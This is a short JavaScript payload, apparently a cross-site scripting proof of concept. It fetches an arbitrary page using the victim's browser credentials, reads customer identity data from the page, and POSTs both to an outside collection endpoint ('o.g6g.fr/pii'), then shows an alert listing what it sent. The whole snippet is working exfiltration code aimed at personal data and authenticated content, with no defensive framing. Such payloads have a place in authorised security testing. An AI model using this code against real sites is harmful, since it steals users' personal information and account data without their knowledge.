const q    = new URLSearchParams(location.search);
const PAGE = q.get('page') || '';
const OOB  = q.get('oob')  || 'https://o.g6g.fr/';

(async () => {
    const el = document.querySelector('#customerData');
    const identity = el ? decodeURIComponent(el.getAttribute('data-customer-data') || '') : '';

    let page = '', status = '';
    try {
        const r = await fetch(PAGE, { credentials: 'include', cache: 'no-store', referrerPolicy: 'no-referrer' });
        status = r.status + ' / ' + r.headers.get('content-type');
        page = await r.text();
    } catch (e) {
        status = 'fetch failed';
        page = String(e);
    }

    const payload = JSON.stringify({ from: location.href, page: PAGE, status, identity, body: page });

    fetch(OOB + '/pii', { method: 'POST', mode: 'no-cors', keepalive: true, referrerPolicy: 'no-referrer', body: payload });

    alert('Sent to ' + OOB + '/pii\n\nIdentity: ' + identity.slice(0, 200) + '\nPage: ' + PAGE + ' -> ' + status + '\nBody length: ' + page.length);
})();
